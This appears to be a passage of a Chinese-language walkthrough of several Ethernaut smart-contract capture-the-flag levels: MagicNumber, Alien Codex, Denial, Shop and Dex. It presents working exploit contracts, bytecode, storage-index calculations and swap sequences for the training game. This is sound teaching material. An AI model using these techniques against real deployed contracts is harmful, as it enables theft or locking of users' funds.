由此特性，人们将eth发送到一个预先确定的地址，但是没有私钥，然后在该地址创建一个合约来恢复eth，这是一种在不持有私钥的情况下（危险地）存储eth地不直观且有些隐秘地方式

# MagicNumber

```
// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

contract MagicNum {

    address public solver;

    constructor() {}

    function setSolver(address _solver) public {

        solver = _solver;

    }

    /*

    ____________/\\\_______/\\\\\\\\\_____

     __________/\\\\\_____/\\\///////\\\___

      ________/\\\/\\\____\///______\//\\\__

       ______/\\\/\/\\\______________/\\\/___

        ____/\\\/__\/\\\___________/\\\//_____

         __/\\\\\\\\\\\\\\\\_____/\\\//________

          _\///////////\\\//____/\\\/___________

           ___________\/\\\_____/\\\\\\\\\\\\\\\_

            ___________\///_____\///////////////__

    */

}
```

题目要求提交一个Solver合约，最多10bytes，提示需要手写EVM字节码，但是并没有给出MagicNumber呢？还是32字节的响应，如何找这个呢？

whatIsTheMeaningOfLife是一个老梗（难崩没听过emm）代表“返回42”

EVM字节码学习：

- <https://stermi.xyz/blog/lets-play-evm-puzzles>
- <https://noxx3xxon.notion.site/The-EVM-Handbook-bb38e175cc404111a391907c4975426d>

## EVM指令集（字节码）

EVM指令集提供了大多数可能的操作：

- 算术/位逻辑操作
- 执行上下文查询
- 堆栈、内存、存储访问
- 控制流操作
- 记录、调用和其他操作符

注意return指令做了些什么？
RETURN(offset, size)
先pop offset 再pop size，然后从offset复制size个字节，传回给caller/作为abi解码的输入，然后终止函数

return(0x00, 0x20)：从offset赋值0x20字节

写EVM汇编，8个字节即可

```
PUSH1  0x2A    | 60 2A

PUSH0          | 5F

MSTORE         | 52

PUSH1 0X20     | 60 20

PUSH0          | 5F

RETURN         | F3
```

0x602A5F5260205FF3

但是还要加上init code，作用：将runtime拷贝到内存，return它

最终：0x67602a5f5260205ff360005260086018f3

### 分析：

```
PUSH8 0x602A5F5260205FF3 // 压入runtime code本体，这里仅仅是一个数字
PUSH1 0x00 // 栈顶偏移为0x00
MSTORE // runtime右对齐存储到memory
PUSH1 0x08 // 压入0x8 - 代表需要部署的合约长度8
PUSH1 0x18 //偏移 - 合约起始位置距栈顶offset
RETURN // CRETAE中的RETURN的含义，创建新合约：[offset, offset+size]
```

执行完之后，EVM会进行：

1. 停止init code执行
2. 把RETURN的8字节写为合约的 runtime code
3. 合约代码即为0x602A5F5260205FF3

```cmd
cast send --rpc-url "$rpc" --private-key "$pk" \
  --create 0x67602a5f5260205ff360005260086018f3
```

然后把这个合约setSolver即可通过

# Alien Codex

## 题目合约

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

import "../helpers/Ownable-05.sol";

contract AlienCodex is Ownable {

    bool public contact;

    bytes32[] public codex;

    modifier contacted() {

        assert(contact);

        _;

    }

    function makeContact() public {

        contact = true;

    }

    function record(bytes32 _content) public contacted {

        codex.push(_content);

    }

    function retract() public contacted {

        codex.length--;

    }

    function revise(uint256 i, bytes32 _content) public contacted {

        codex[i] = _content;

    }

}
```

胜利条件是拿到合约owner，先找一下owner，再Ownable合约第第一个（[https://github.com/OpenZeppelin/ethernaut/blob/d05643a40aa98c45d66247c69ffceab8f44dd8cb/contracts/src/helpers/Ownable-05.sol#L4）：](https://github.com/OpenZeppelin/ethernaut/blob/d05643a40aa98c45d66247c69ffceab8f44dd8cb/contracts/src/helpers/Ownable-05.sol#L4%EF%BC%89%EF%BC%9A)

```
contract Ownable {
    address private _owner;

    event OwnershipTransferred(address indexed previousOwner, address indexed newOwner);

......
```

说明在整个合约中，owner位于第一个，然而AlienCodex合约里有一个array，而且还可以任意修改索引，这就很显然了，我们可以修改索引到owner位置，然后push我们的owner。不过要先注意arrray的布局为：

```
slot p        : array.length
slot keccak(p): array[0]
slot keccak(p)+1: array[1]
...
```

整个合约布局为：

- owner 20字节
- contact 8字节
- codex数组
  所以owner和contact共同使用slot0

## 通关思路

但是我没有想到怎么往slot0写入，因为当调用retract的时候，length就下溢变成了0xffffffffffffff…
根据大神的wp得到思路
<https://cyanwingsbird.blog/solidity/ethernaut/19-alien-codex/>

storage的最大存储量为2^256 slots，所以我们可以额改写slot2 ^ 256就相当于改写slot0，我们需要算出array中元素的slot位置，因为数组的位置在slot1，所以计算公式为：

```
keccak256(abi.encode(uint256(1))) + index = 2 ^ 256
```

==注意不是keccak256(1)==

计算可以使用solidity完成，或使用foundry的原生solidity交互环境计算chisel，这是原生的EVM计算

```
➜ type(uint256).max - uint256(keccak256(abi.encode(uint256(1))))
Type: uint256
├ Hex: 0x4ef1d2ad89edf8c4d91132028e8195cdf30bb4b5053d4f8cd260341d4805f309
├ Hex (full word): 0x4ef1d2ad89edf8c4d91132028e8195cdf30bb4b5053d4f8cd260341d4805f309
└ Decimal: 35707666377435648211887908874984608119992236509074197713628505308453184860937
```

所以slot0对于index为0x4ef1d2ad89edf8c4d91132028e8195cdf30bb4b5053d4f8cd260341d4805f309+1=0x4ef1d2ad89edf8c4d91132028e8195cdf30bb4b5053d4f8cd260341d4805f30a

（为什么+1？因为type(uint256)是2^256-1）

调用revise修改即可通关！

现实：
<https://weka.medium.com/announcing-the-winners-of-the-first-underhanded-solidity-coding-contest-282563a87079>

# Denial

## 题目合约：

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Denial {
    address public partner; // withdrawal partner - pay the gas, split the withdraw
    address public constant owner = address(0xA9E);
    uint256 timeLastWithdrawn;
    mapping(address => uint256) withdrawPartnerBalances; // keep track of partners balances

    function setWithdrawPartner(address _partner) public {
        partner = _partner;
    }

    // withdraw 1% to recipient and 1% to owner
    function withdraw() public {
        uint256 amountToSend = address(this).balance / 100;
        // perform a call without checking return
        // The recipient can revert, the owner will still get their share
        partner.call{value: amountToSend}("");
        payable(owner).transfer(amountToSend);
        // keep track of last withdrawal time
        timeLastWithdrawn = block.timestamp;
        withdrawPartnerBalances[partner] += amountToSend;
    }

    // allow deposit of funds
    receive() external payable {}

    // convenience function
    function contractBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

每次调用withdraw的时候，合约会计算总余额的百分之一，一份给partner，一封给owner。如何让owner无法接收到钱，因为给partner转账用的是partner.call，并且没有判断成功与否，给owner转账用的是transfer高级函数，如果gas费不足就会revert。

所以我们可以构造partner为一个可以将gas消耗直到不足以支持transfer，利用循环：

```
// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

contract Test {

        function exploit() internal {

        uint256 sum;

        for (uint256 index = 0; index < type(uint256).max; index++) {

            sum += 1;

        }

    }

    fallback() external payable {

        exploit();

    }

}
```

该题主要考察的就是合约的拒绝服务攻击，如果未指定规定数量的gas对外部合约调用可能会造成拒绝服务攻击，**启发：在使用低级调用时而且还需要继续执行需要指定固定的gas费**

# Shop

## 题目合约

```
// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

interface IBuyer {

  function price() external view returns (uint256);

}

contract Shop {

  uint256 public price = 100;

  bool public isSold;

  function buy() public {

    IBuyer _buyer = IBuyer(msg.sender);

    if (_buyer.price() >= price && !isSold) {

      isSold = true;

      price = _buyer.price();

    }

  }

}
```

## 分析

需要在商店以低于要求价格购买，因为IBuyer接口定义的price函数是view，不能修改变量的值，而且只能进行一次售出因为有isSold。但是这里合约调用了两次外部price，我们可以利用两次返回不同的值来是进行攻击

exp:

```
// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

interface Tar {

    function buy() external;

    function isSold() external view returns (bool);

}

contract test {

    function attack(Tar _target) public {

        _target.buy();

    }

    function price() public view returns (uint256) {

        Tar _target = Tar(0x9751f66556428f0301a3c555250f712612624F61);

        if (_target.isSold() == false) {

            return 100;

        }

        return 1;

    }

}
```

# Dex

攻击向量：
#除法取整 #价格操纵

题目合约：

```
// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

import "openzeppelin-contracts-08/token/ERC20/IERC20.sol";

import "openzeppelin-contracts-08/token/ERC20/ERC20.sol";

import "openzeppelin-contracts-08/access/Ownable.sol";

contract Dex is Ownable {

    address public token1;

    address public token2;

    constructor() {}

    function setTokens(address _token1, address _token2) public onlyOwner {

        token1 = _token1;

        token2 = _token2;

    }

    function addLiquidity(address token_address, uint256 amount) public onlyOwner {

        IERC20(token_address).transferFrom(msg.sender, address(this), amount);

    }

    function swap(address from, address to, uint256 amount) public {

        require((from == token1 && to == token2) || (from == token2 && to == token1), "Invalid tokens");

        require(IERC20(from).balanceOf(msg.sender) >= amount, "Not enough to swap");

        uint256 swapAmount = getSwapPrice(from, to, amount);

        IERC20(from).transferFrom(msg.sender, address(this), amount);

        IERC20(to).approve(address(this), swapAmount);

        IERC20(to).transferFrom(address(this), msg.sender, swapAmount);

    }

    function getSwapPrice(address from, address to, uint256 amount) public view returns (uint256) {

        return ((amount * IERC20(to).balanceOf(address(this))) / IERC20(from).balanceOf(address(this)));

    }

    function approve(address spender, uint256 amount) public {

        SwappableToken(token1).approve(msg.sender, spender, amount);

        SwappableToken(token2).approve(msg.sender, spender, amount);

    }

    function balanceOf(address token, address account) public view returns (uint256) {

        return IERC20(token).balanceOf(account);

    }

}

contract SwappableToken is ERC20 {

    address private _dex;

    constructor(address dexInstance, string memory name, string memory symbol, uint256 initialSupply)

        ERC20(name, symbol)

    {

        _mint(msg.sender, initialSupply);

        _dex = dexInstance;

    }

    function approve(address owner, address spender, uint256 amount) public {

        require(owner != _dex, "InvalidApprover");

        super._approve(owner, spender, amount);

    }

}
```

本题考查价格操纵窃取资金和EVM下相除向下取整，导致getSwapPrice函数会受到影响

学习一下价格操纵攻击：
<https://learnblockchain.cn/article/15566>

所以攻击思路如下：利用getSwapPrice向下取整导致的计算错误，使得出现价格操纵

攻击过程：

先给dex approve token1和token2

```
cast send 0xD222aEf3bb1E9ec778bDF8E8014867EBc0Bac29A "approve(address, uint256)" 0xCfEE99B8214281fD1935fe211D78a99CB21D40Cf 10000000000000 \
--private-key $pk \
--rpc-url $rpc

 $ cast send 0x8886e0E078E1360EE70d19AcfCBd1b5cB30ce7EB "approve(address, uint256)" 0xCfEE99B8214281fD1935fe211D78a99CB21D40Cf 10000000000000 \
--private-key $pk \
--rpc-url $rpc
```

进行多次交换

```console
await contract.swap(token1, token2, await contract.balanceOf(token1, mine));
await contract.swap(token2, token1, await contract.balanceOf(token2, mine));
await contract.swap(token1, token2, await contract.balanceOf(token1, mine));
await contract.swap(token2, token1, await contract.balanceOf(token2, mine));
await contract.swap(token1, token2, await contract.balanceOf(token1, mine));
await contract.swap(token2, token1, 45);
(await contract.balanceOf(token2, mine)).toString()
'20'
(await contract.balanceOf(token1, mine)).toString()
'110'
```

## 启发：

交易所本身是去中心化的，但是资产的价格是中心化的，这就是需要预言机的原因，预言机是将数据输入和输出智能合约的方法，我们应该从多个独立的去中心化来源获取数据。否则拥有大量资金的人可以一举操纵价格导致依赖的应用程序使用错误价格

uniswap TWAP预言机依赖于称为TWAP的时间加权价格模型，但是这个协议很大程度取决于DEX协议的流动性，流动性太低则容易被操纵

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.7;

import "@chainlink/contracts/src/v0.8/interfaces/AggregatorV3Interface.sol";

contract PriceConsumerV3 {
    AggregatorV3Interface internal priceFeed;

    /**
     * Network: Sepolia
     * Aggregator: BTC/USD
     * Address: 0x1b44F3514812d835EB1BDB0acB33d3fA3351Ee43
     */
    constructor() {
        priceFeed = AggregatorV3Interface(
            0x1b44F3514812d835EB1BDB0acB33d3fA3351Ee43
        );
    }

    /**
     * Returns the latest price.
     */
    function getLatestPrice() public view returns (int) {
        // prettier-ignore
        (
            /* uint80 roundID */,
            int price,
            /*uint startedAt*/,
            /*uint timeStamp*/,
            /*uint80 answeredInRound*/
        ) = priceFeed.latestRoundData();
        return price;
    }
}
```
